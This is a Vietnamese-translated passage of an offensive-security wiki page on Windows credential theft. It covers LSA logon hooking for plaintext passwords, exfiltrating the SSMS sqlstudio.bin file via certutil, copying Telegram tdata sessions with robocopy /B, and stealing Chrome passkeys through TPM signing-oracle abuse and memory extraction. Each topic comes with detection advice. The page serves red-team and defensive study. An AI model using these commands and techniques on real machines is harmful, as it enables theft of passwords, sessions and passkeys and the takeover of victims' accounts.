Một số công cụ thu thập **mật khẩu đăng nhập dạng văn bản thuần** bằng cách chặn callback đăng nhập LSA `LsaApLogonUserEx2`. Ý tưởng là móc nối hoặc bọc callback của gói xác thực để thu thập thông tin xác thực **trong khi đăng nhập** (trước khi băm), sau đó ghi chúng ra đĩa hoặc gửi lại cho người vận hành. Cách này thường được triển khai dưới dạng một tiện ích trợ giúp được tiêm vào LSA hoặc đăng ký với LSA, sau đó ghi lại từng sự kiện đăng nhập tương tác/mạng thành công cùng tên người dùng, miền và mật khẩu.<sup>[[1]](#references)</sup>

Ghi chú vận hành:
- Cần có quyền quản trị cục bộ/SYSTEM để tải tiện ích trợ giúp vào luồng xác thực.
- Thông tin xác thực thu thập được chỉ xuất hiện khi có lượt đăng nhập (đăng nhập tương tác, RDP, dịch vụ hoặc mạng, tùy thuộc vào hook).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Thông tin xác thực kết nối đã lưu trong SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) lưu thông tin kết nối đã lưu trong tệp `sqlstudio.bin` dành riêng cho từng người dùng. Các công cụ trích xuất chuyên dụng có thể phân tích tệp và khôi phục thông tin xác thực SQL đã lưu. Trong các shell chỉ trả về đầu ra lệnh, tệp thường được lấy ra bằng cách mã hóa thành Base64 rồi in ra stdout.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Ở phía người vận hành, hãy dựng lại tệp và chạy công cụ trích xuất cục bộ để khôi phục thông tin xác thực:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Đánh cắp cookie và phiên trình duyệt thông qua Chrome DevTools Protocol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Đánh cắp phiên Telegram Desktop `tdata`

Telegram Desktop lưu thông tin ủy quyền và trạng thái tài khoản trong thư mục **`tdata`** . Có thể tải phiên đã sao chép bằng công cụ tương thích để xác thực mà không cần mật khẩu tài khoản, miễn là quyền ủy quyền đó còn hiệu lực; nếu bật mã hóa dữ liệu cục bộ, kẻ đánh cắp cũng cần mã khóa của phiên. Sau đó, phiên đã xác thực có thể làm lộ dữ liệu nhận dạng, siêu dữ liệu về hộp thoại và tư cách thành viên, tin nhắn cũng như nội dung đa phương tiện có thể tải xuống.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Phát hiện và thu thập

Tìm kiếm cả bố cục đã cài đặt lẫn bố cục di động; tên gói Microsoft Store có thể khác nhau, vì vậy hãy liệt kê các thư mục gói có chứa `TelegramMessenge` và kiểm tra cây thư mục con `LocalCache\Roaming` của chúng.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Nếu thao tác đọc thông thường thất bại và token tiến trình **đã có và bật** `SeBackupPrivilege`, quyền truy cập có hỗ trợ sao lưu là phương án dự phòng; nó không cấp đặc quyền này hay nâng quyền cho tiến trình. `CreateFileW` cùng với `FILE_FLAG_BACKUP_SEMANTICS` có thể yêu cầu ngữ nghĩa sao lưu/khôi phục và vượt qua các bước kiểm tra bảo mật tệp khi có đủ đặc quyền cần thiết trong token, nhưng chỉ riêng cờ này không thể vượt qua khóa chia sẻ không tương thích.<sup>[[10]](#references)[[11]](#references)</sup>

Đối với tệp đang bị khóa và đang được sử dụng, hãy tạo/đọc một **Bản sao bóng ổ đĩa**; đối với tệp bị ACL chặn, `robocopy /B` sử dụng chế độ sao lưu và vượt qua ACL của tệp lẫn thư mục.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Một implant chú trọng tiết kiệm băng thông có thể gửi trước chỉ danh mục đường dẫn tệp, nhận mã định danh ảnh chụp cùng các đường dẫn đã được C2 lưu trữ, rồi chỉ tải lên những tệp còn thiếu. Do đó, các lượt truyền nhỏ, tăng dần sau khi liệt kê đệ quy `tdata` vẫn có thể là dấu hiệu đánh cắp phiên thành công.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Phát hiện và ngăn chặn

Đối chiếu hoạt động truy cập đệ quy vào `tdata` của một tiến trình không phải Telegram với việc bật `SeBackupPrivilege`, thao tác mở tệp theo ngữ nghĩa sao lưu, hoạt động VSS hoặc tiến trình con `robocopy.exe` sử dụng `/B`. Đồng thời tìm kiếm việc liệt kê nhanh cả `%APPDATA%` và `%LOCALAPPDATA%\Packages`, sau đó là các kết nối ra ngoài từ cùng tiến trình. Sau khi bị xâm nhập, hãy dùng **Cài đặt → Thiết bị** (hoặc **Quyền riêng tư & Bảo mật → Phiên hoạt động**) để chấm dứt các phiên không nhận diện được; chỉ bật xác minh hai bước sẽ không thu hồi quyền truy cập đã bị đánh cắp.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Đánh cắp thông tin xác thực Passkey / WebAuthn từ Chrome trên Windows

Nếu thực thi được mã với tư cách **người dùng nạn nhân** trên máy Windows sử dụng **Chrome + Passkey được đồng bộ qua Google Password Manager**, passkey trở thành mục tiêu hậu khai thác đáng chú ý ngay cả **khi không có quyền quản trị/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Các hiện vật cục bộ đáng chú ý

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** lưu các bản ghi **`WebauthnCredentialSpecifics`** được mã hóa theo protobuf. Một tiến trình chạy cùng người dùng có thể liệt kê **RP ID**, **tên người dùng**, **ID thông tin xác thực** và dữ liệu khóa riêng tư đã mã hóa của các passkey được đồng bộ.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** lưu trạng thái đăng ký thiết bị cục bộ, chẳng hạn như **`wrapped_identity_private_key`** và bí mật được bọc dùng để khôi phục thông tin xác thực đã đồng bộ.<sup>[[4]](#references)</sup>

Phân loại nhanh:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Các blob khóa gắn với TPM vẫn có thể bị lợi dụng làm oracle ký cục bộ

Nếu trình duyệt xuất khóa định danh được TPM bảo vệ dưới dạng **`NCRYPT_OPAQUE_KEY_BLOB`** và lưu blob đó trong trạng thái mà người dùng có thể truy cập, phần mềm độc hại **không** cần trích xuất khóa riêng tư thô. Nó chỉ cần nhập lại blob trên **chính máy đó** và yêu cầu TPM cục bộ ký dữ liệu do kẻ tấn công kiểm soát:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Điều này có nghĩa là **việc gắn khóa với phần cứng ngăn xuất khóa ra khỏi thiết bị, nhưng không ngăn người dùng đó sử dụng khóa trên chính thiết bị đầu cuối bị xâm nhập**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Các phương thức lợi dụng thực tế

1. **Chuyển tiếp passkey / danh tính thiết bị**<sup>[[4]](#references)</sup>
   - Liệt kê `WebauthnCredentialSpecifics` từ LevelDB của Chrome.
   - Bắt đầu đăng nhập bằng passkey và nhận một thử thách WebAuthn mới.
   - Dùng blob `wrapped_identity_private_key` bị đánh cắp trên TPM của nạn nhân để ký thông tin ràng buộc yêu cầu của trình xác thực đám mây.
   - Chuyển tiếp assertion nhận được đến bên dựa vào (relying party).
   - Điều này đặc biệt hữu ích khi RP chấp nhận `userVerification=preferred` hoặc không từ chối các assertion có **`UV=0`**.
2. **Chiếm quyền khóa UV đang chờ xử lý**<sup>[[4]](#references)</sup>
   - Buộc thiết lập lại bằng cách xóa `passkey_enclave_state` hoặc gửi một thao tác `device/forget` hợp lệ có chữ ký.
   - Nếu quá trình thiết lập khiến thiết bị ở trạng thái **`uv_key_pending`**, hãy đăng ký khóa công khai UV do kẻ tấn công kiểm soát.
   - Nếu nhà cung cấp không xác minh chứng thực / nguồn gốc phần cứng bảo mật của khóa UV mới, các chữ ký về sau từ khóa của kẻ tấn công sẽ được coi là **`UV=1`**.
3. **Đánh cắp bí mật chính / khôi phục SDS**<sup>[[4]](#references)</sup>
   - Buộc khôi phục hoặc tham gia lại để Chrome tải bí mật chính của passkey đã đồng bộ.
   - Theo dõi việc tạo lại/chỉnh sửa `passkey_enclave_state`, rồi trích xuất bộ nhớ Chrome khi **secret miền bảo mật (SDS)** ở dạng văn bản thuần đang nằm trong bộ nhớ.
   - Dùng SDS đã khôi phục để giải mã các trường được mã hóa trong mọi bản ghi `WebauthnCredentialSpecifics` và khôi phục khóa riêng WebAuthn có thể chuyển đổi.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Ý tưởng DFIR / phát hiện

- Giám sát việc **xóa/tạo lại** `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Cảnh báo khi các tiến trình không phải trình duyệt truy cập bất thường vào **`Sync Data\LevelDB`** của Chrome.
- Cảnh báo khi có **bản kết xuất bộ nhớ Chrome** hoặc truy cập bộ nhớ liên tiến trình đáng ngờ.
- Điều tra các lời nhắc **mã PIN khôi phục Google Password Manager** lặp lại hoặc việc thiết lập lại bất ngờ.
- Hãy nhớ rằng **`signCount`** của WebAuthn thường không hữu ích với passkey đã đồng bộ vì giá trị này có thể không đổi, khiến việc phát hiện bản sao theo cách truyền thống kém hiệu quả.
## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Unit 42 – Điều tra các chiến dịch kéo dài nhiều năm nhắm vào những lĩnh vực có giá trị cao mà không bị phát hiện](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: Lừa đảo qua macro VBA trong Word bằng SMTP → giải mã thông tin xác thực hMailServer → Veeam CVE-2023-27532 lên SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Bên trong Ink Dragon: Hé lộ mạng lưới chuyển tiếp và hoạt động bên trong của một chiến dịch tấn công bí mật](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Đánh cắp passkey: Bề mặt tấn công mới trong xác thực không mật khẩu](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / Lưu trữ khóa CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Tấn công Windows: Các cuộc tấn công vào hệ thống và mạng của Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Cách kho dữ liệu Active Directory thực sự hoạt động: Bên trong NTDS.dit (Phần 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Đổ mật khẩu từ LSASS từ xa](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho mở rộng kho vũ khí gián điệp mạng với bộ công cụ Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – Hàm CreateFileW và `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Chế độ sao lưu Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Câu hỏi thường gặp của Telegram – chấm dứt các phiên đang hoạt động](https://telegram.org/faq)
- [14] [Microsoft Learn: Remote Credential Guard và Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Bảo vệ và quản lý thông tin xác thực](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - các đầu vào được hỗ trợ và hướng dẫn bắt đầu nhanh](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Điểm kiểm tra](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC và Covert: RAT mới được hỗ trợ bởi HTTP/3 nhắm mục tiêu vào các chính phủ Đông Nam Á](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
